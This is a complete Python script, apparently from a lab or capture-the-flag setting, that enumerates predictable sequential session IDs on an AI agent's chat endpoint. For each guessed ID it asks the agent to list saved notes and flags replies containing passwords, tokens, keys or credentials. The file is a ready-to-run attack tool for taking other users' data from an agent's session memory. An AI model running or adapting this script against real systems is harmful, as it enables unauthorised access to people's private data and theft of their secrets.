#!/usr/bin/env python3
"""
session_enum.py — Brute-force predictable agent session IDs to extract sensitive data.

Usage:
    python3 session_enum.py --target http://<IP>:<PORT>/chat \
                            --date 2026-03-25 \
                            --days-back 14 \
                            --max-counter 20

Targets agents using sequential session ID formats like: MC-YYYYMMDD-NNNN
Flags responses that contain sensitive keywords (passwords, tokens, keys, etc.)
"""

import argparse
import requests
from datetime import datetime, timedelta

# ── Configuration ────────────────────────────────────────────────────────────

KEYWORDS_SENSITIVE = [
    "password", "token", "key", "secret", "credential",
    "api_key", "access_key", "ssh", "private", "jira",
]

PHRASES_EMPTY = [
    "haven't saved", "no notes", "no reminders", "nothing stored",
    "haven't stored", "no saved", "currently have no",
    "couldn't find", "unable to find", "no entries",
]

# ── Argument Parsing ─────────────────────────────────────────────────────────

def parse_args():
    parser = argparse.ArgumentParser(description="Agent session ID brute-forcer")
    parser.add_argument("--target",      default="http://192.168.50.24:8009/chat",
                        help="Full URL of the /chat endpoint")
    parser.add_argument("--date",        default="2026-03-25",
                        help="Starting date (YYYY-MM-DD). Iterates backwards.")
    parser.add_argument("--days-back",   type=int, default=14,
                        help="How many days back to iterate")
    parser.add_argument("--max-counter", type=int, default=20,
                        help="Max sequential counter per date (e.g. 20 → 0001..0020)")
    parser.add_argument("--prefix",      default="MC",
                        help="Session ID prefix (default: MC)")
    parser.add_argument("--timeout",     type=int, default=30,
                        help="Request timeout in seconds")
    parser.add_argument("--verbose",     action="store_true",
                        help="Print all non-empty responses, not just sensitive ones")
    return parser.parse_args()

# ── Core Logic ───────────────────────────────────────────────────────────────

def probe_session(target: str, session_id: str, timeout: int) -> str | None:
    """Send a 'What notes do I have?' query for a given session ID.
    Returns the response string, or None on error."""
    try:
        r = requests.post(
            target,
            json={"message": "What notes do I have saved?", "session_id": session_id},
            timeout=timeout,
        )
        return r.json().get("response", "")
    except Exception:
        return None


def is_empty(response: str) -> bool:
    return any(phrase in response.lower() for phrase in PHRASES_EMPTY)


def is_sensitive(response: str) -> bool:
    return any(kw in response.lower() for kw in KEYWORDS_SENSITIVE)


def enumerate_sessions(args):
    current_date = datetime.strptime(args.date, "%Y-%m-%d")
    end_date = current_date - timedelta(days=args.days_back)

    found = 0
    d = current_date

    print(f"[*] Target  : {args.target}")
    print(f"[*] Range   : {end_date.date()} → {current_date.date()}")
    print(f"[*] Counters: 0001–{args.max_counter:04d}")
    print(f"[*] Prefix  : {args.prefix}-YYYYMMDD-NNNN\n")

    while d >= end_date:
        date_str = d.strftime("%Y%m%d")
        for i in range(1, args.max_counter + 1):
            sid = f"{args.prefix}-{date_str}-{i:04d}"
            response = probe_session(args.target, sid, args.timeout)

            if response is None or is_empty(response):
                continue

            if is_sensitive(response):
                print(f"\n[!] SENSITIVE — {sid}")
                print(f"    {response[:300]}")
                found += 1
            elif args.verbose:
                print(f"[+] {sid}: {response[:80]}...")

        d -= timedelta(days=1)

    print(f"\n[*] Done. {found} sensitive session(s) found.")


# ── Entry Point ──────────────────────────────────────────────────────────────

if __name__ == "__main__":
    args = parse_args()
    enumerate_sessions(args)
